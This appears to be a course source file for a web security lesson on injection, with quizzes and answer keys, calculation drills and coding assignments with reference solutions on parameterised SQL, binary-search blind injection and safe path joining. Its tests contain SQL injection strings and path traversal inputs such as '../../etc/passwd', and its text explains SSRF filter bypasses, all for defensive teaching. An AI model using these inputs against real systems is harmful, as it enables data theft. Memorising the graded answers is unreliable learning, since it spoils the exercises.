K.quiz('m', 'What must be true for a UNION SELECT injection to work?', ['The tables must be empty', 'Both queries must return the same number of columns with compatible types', 'The database must be SQLite', 'The password must be known'], 1, 'Column count.', 'Attackers probe it with ORDER BY n.')
K.quiz('m', 'Which input escapes /srv/app/uploads when joined naively?', ['report.pdf', '../../../etc/passwd', 'photos/report.pdf', 'a.txt'], 1, 'Dot dot.', 'Normalise, then check the base folder.')
K.quiz('m', 'Why is 2130706433 dangerous in an SSRF filter that blocks the text "127.0.0.1"?', ['It is a port', 'It is 127.0.0.1 written as one number, so a text filter misses it', 'It is IPv6', 'It is a domain'], 1, 'Same address.', 'Check the parsed address, not the text.')
K.quiz('h', 'What did AWS IMDSv2 change to blunt SSRF?', ['It moved the address', 'Metadata needs a session token from a PUT request first', 'It removed credentials', 'It added a password'], 1, 'Token first.', 'Simple SSRF can usually only send GET.')
K.quiz('h', 'Why are table and column names not protected by placeholders?', ['They are, always', 'Placeholders stand for values only, so identifiers must come from an allow list', 'They are encrypted', 'SQL has no identifiers'], 1, 'Values only.', 'Typical case: a user chosen ORDER BY column.')
K.quiz('h', 'What made Shellshock (2014) so widespread?', ['It was in Windows', 'Bash ran commands hidden in environment variables, and web servers put request headers in environment variables', 'It used SQL', 'It needed physical access'], 1, 'Headers to env.', 'CGI scripts on millions of servers were exposed.')
K.quiz('h', 'Loading an untrusted file with pickle.loads is risky because', ['It is slow', 'Unpickling can run arbitrary code chosen by whoever made the file', 'It loses data', 'It needs a GPU'], 1, 'Code on load.', 'Use JSON for untrusted data.')
K.quiz('x', 'In the style of a CMU 15-330 question: an SSRF filter resolves the host, checks the address, then calls a library that resolves the host again. What attack defeats it?', ['Path traversal', 'DNS rebinding: the name returns a public address for the check and a private one for the fetch', 'Clickjacking', 'Blind SQLi'], 1, 'Time of check versus time of use.', 'Connect to the exact address that was checked.')
K.quiz('x', 'In the style of an IIT Delhi COL759 exam: a time based blind injection can make the reply take 0, 2, 4 or 6 seconds. How many bits does each request leak at most?', ['1', '2', '4', '6'], 1, 'log<sub>2</sub> 4.', 'Four distinguishable outcomes give 2 bits.')

K.calc('e', 'How many yes or no questions does binary search need for one byte (256 values)?', '8', 'log<sub>2</sub> 256.', ['Each answer halves the range.', '256 = 2<sup>8</sup>.', eq('8 questions')], check=8)
K.calc('e', 'Write 127.0.0.1 as one 32 bit number.', '2130706433', 'Powers of 256.', ['127 &times; 2<sup>24</sup> = 2130706432.', 'Add 0 + 0 + 1.', eq('2130706433')], check=127 * 2 ** 24 + 1)
K.calc('e', 'At most how many questions per printable character (95 values)?', '7', 'Round log<sub>2</sub> 95 up.', ['log<sub>2</sub> 95 = 6.57.', 'Round up.', eq('7')], check=7)
K.calc('m', 'About how many requests to leak a 32 character token at 7 per character?', '224', 'Multiply.', ['32 characters.', '7 questions each.', eq('32 &times; 7 = 224')], check=224)
K.calc('m', 'Write 10.0.0.12 as one 32 bit number.', '167772172', '10 &times; 2<sup>24</sup> + 12.', ['10 &times; 16777216 = 167772160.', 'Add 12.', eq('167772172')], check=10 * 2 ** 24 + 12)
K.calc('m', 'A time based attack asks 224 questions. Half are true and wait 5 s each. Total delay in seconds?', '560', '112 true answers.', ['224 / 2 = 112 true.', '112 &times; 5.', eq('560 s')], check=560)
K.calc('m', 'Entropy in bits of a random 32 character token over 95 symbols? Round to a whole number.', '210', '32 log<sub>2</sub> 95.', ['log<sub>2</sub> 95 = 6.570.', '32 &times; 6.570 = 210.2.', eq('210 bits')], check=210)
K.calc('m', 'A token is 16 hex characters. Questions to leak it by binary search?', '64', '4 per hex character.', ['16 values per character.', 'log<sub>2</sub> 16 = 4.', eq('16 &times; 4 = 64')], check=64)
K.calc('h', 'How many addresses are in 10.0.0.0/8?', '16777216', '2<sup>32&minus;8</sup>.', ['8 bits fixed.', '24 bits free.', eq('2<sup>24</sup> = 16777216')], check=2 ** 24)
K.calc('h', 'How many addresses are in 172.16.0.0/12?', '1048576', '2<sup>20</sup>.', ['12 bits fixed.', '20 bits free.', eq('2<sup>20</sup> = 1048576')], check=2 ** 20)
K.calc('h', 'A rate limit allows 1 request per second. Minutes to send 224 blind injection requests? Round to 2 decimals.', '3.73', 'Divide by 60.', ['224 seconds.', '224 / 60.', eq('3.73 minutes')], check=round(224 / 60, 2))
K.calc('h', 'What fraction of all IPv4 addresses are RFC 1918 private? Round to 4 decimals.', '0.0042', 'Add the three blocks.', ['2<sup>24</sup> + 2<sup>20</sup> + 2<sup>16</sup> = 17891328.', 'Divide by 2<sup>32</sup> = 4294967296.', eq('0.0042')], check=round((2 ** 24 + 2 ** 20 + 2 ** 16) / 2 ** 32, 4))
K.calc('x', 'With 4 distinguishable delays (2 bits per request), how many requests to leak 210 bits?', '105', '210 / 2.', ['Each request gives 2 bits.', '210 / 2.', eq('105 requests')], check=105)
K.calc('x', 'Guessing a uniformly random printable character one value at a time, what is the expected number of guesses?', '48', '(n + 1) / 2.', ['Equally likely to be at any of 95 positions.', 'Mean position = (95 + 1) / 2.', eq('48, against at most 7 for binary search')], check=48)

K.assign('safe_login', 'e', 'A parameterised login',
         '<p>The starter creates an in memory SQLite table <code>users(name, pw)</code>. Write <code>safe_login(name, pw)</code> that returns True if a row matches both values and False otherwise, using a query with <code>?</code> placeholders. The injection attempts in the tests must fail.</p>',
         '''
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, pw TEXT)")
db.execute("INSERT INTO users VALUES ('alice', 'h_7f3a'), ('bob', 'h_91cc')")

def safe_login(name, pw):
    # your code here
    pass
''', [('safe_login("bob", "h_91cc")', True), ('safe_login("bob", "wrong")', False), ('safe_login("alice\' --", "x")', False), ('safe_login("\' OR \'1\'=\'1", "\' OR \'1\'=\'1")', False)],
         '''
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, pw TEXT)")
db.execute("INSERT INTO users VALUES ('alice', 'h_7f3a'), ('bob', 'h_91cc')")

def safe_login(name, pw):
    rows = db.execute("SELECT 1 FROM users WHERE name = ? AND pw = ?", (name, pw)).fetchall()
    return len(rows) > 0
''', 'Pass the values as a tuple in the second argument of execute.', '<p>A real app would store a slow password hash such as Argon2 and compare it in code, as in the hashing chapter.</p>')
K.assign('leak', 'm', 'Binary search over a yes or no oracle',
         '<p>Write <code>leak(oracle, lo, hi)</code>. <code>oracle(m)</code> returns True when the secret is greater than m. Find the secret in the range lo to hi with binary search and return <code>[secret, questions]</code>, where questions is how many times you called the oracle.</p>',
         '''
def leak(oracle, lo, hi):
    # your code here
    pass
''', [('leak(lambda m: 75 > m, 32, 126)', [75, 7]), ('leak(lambda m: 126 > m, 32, 126)', [126, 6]), ('leak(lambda m: 5 > m, 0, 9)', [5, 4]), ('leak(lambda m: 0 > m, 0, 0)', [0, 0])],
         '''
def leak(oracle, lo, hi):
    questions = 0
    while lo < hi:
        mid = (lo + hi) // 2
        questions += 1
        if oracle(mid):
            lo = mid + 1
        else:
            hi = mid
    return [lo, questions]
''', 'Keep lo and hi, ask about the middle, and move one end each time.', '<p>This is exactly what sqlmap does with a boolean condition such as unicode(substr(token, i, 1)) &gt; m.</p>')
K.assign('safe_path', 'h', 'A safe file path',
         '<p>Write <code>safe_path(base, name)</code> using <code>posixpath</code>. Join base and name, normalise the result, and return it if it is still inside base (use <code>posixpath.commonpath</code>). Otherwise return None.</p>',
         '''
import posixpath

def safe_path(base, name):
    # your code here
    pass
''', [('safe_path("/srv/up", "a.pdf")', '/srv/up/a.pdf'), ('safe_path("/srv/up", "../../etc/passwd")', None), ('safe_path("/srv/up", "x/../a.pdf")', '/srv/up/a.pdf'), ('safe_path("/srv/up", "/etc/shadow")', None), ('safe_path("/srv/up", "../up2/a")', None)],
         '''
import posixpath

def safe_path(base, name):
    full = posixpath.normpath(posixpath.join(base, name))
    if posixpath.commonpath([full, base]) != base:
        return None
    return full
''', 'join, then normpath, then compare commonpath with base.', '<p>The last test matters: /srv/up2 starts with the text /srv/up, so a startswith check would wrongly allow it. commonpath compares whole folder names.</p>')

K.must('Injection idea', 'Input pasted into a command becomes code. Phrack 1998. OWASP: number 1 2010 to 2017, A03 2021, A05 2025. Fix: keep code and data apart.')
K.must('SQL injection', 'Quote + comment (--), OR always true, UNION (same column count), stacked queries. Fix: placeholders, allow lists for identifiers, least privilege, generic errors.')
K.must('Blind SQLi', 'One bit per request. Binary search: &lceil;log<sub>2</sub> n&rceil; per character (7 for 95). Time based with SLEEP. sqlmap. Hiding errors does not fix it.')
K.must('Command injection', '<code>; &amp;&amp; || | $( )</code> and newline. Fix: subprocess list with shell=False, allow lists, shlex.quote as last resort. Shellshock CVE-2014-6271.')
K.must('SSRF', 'Server fetches internal URLs. 169.254.169.254 metadata, Capital One 2019. Resolve, block private, loopback, link local, pin the address, no redirects, IMDSv2.')
K.must('Paths and objects', 'normpath then commonpath with base. CVE-2021-41773. Never unpickle untrusted data. No user written templates (SSTI).')

T = K.topic(
    slug='cy-injection', topic='cy-injection', step=(1, 'Attacking and defending the web', 'cy-a1', 'How the web works, the OWASP Top 10, and the injection, cross site and server side request attacks behind most web breaches.', 'Intermediate'),
    title='Injection: SQL, blind SQL, commands, SSRF and paths', short='Injection', badge='1.2', minutes=80,
    lead='Why pasting input into a command is so dangerous and how to stop it: SQL injection on a real SQLite database with comments, always true conditions and UNION, parameterised queries, blind injection by binary search with the information theory behind it, OS command injection and Shellshock, server side request forgery against the cloud metadata service, and path traversal, pickle and template injection.',
    desc='injection, SQL injection, SQLi, parameterised query, prepared statement, UNION, tautology, blind SQL injection, time based, binary search, sqlmap, Heartland, TalkTalk, MOVEit, command injection, shell metacharacters, subprocess, shell=False, shlex, Shellshock, SSRF, server side request forgery, cloud metadata, 169.254.169.254, IMDSv2, Capital One, DNS rebinding, path traversal, directory traversal, CVE-2021-41773, insecure deserialisation, pickle, template injection, SSTI, WAF, least privilege, CWE-89, CWE-78, CWE-918, CWE-22',
    summary='SQL and blind SQL injection, parameterised queries, command injection, SSRF and the metadata service, path traversal and deserialisation.',
    keywords=['injection', 'SQL injection', 'blind SQLi', 'parameterised query', 'command injection', 'SSRF', 'path traversal', 'pickle', 'sqlmap', 'Capital One'],
    recap='<p>Every injection is data read as code. Use interfaces that keep them apart, validate against allow lists, and run with least privilege so one mistake cannot take everything.</p>',
    added='2026-11-15')
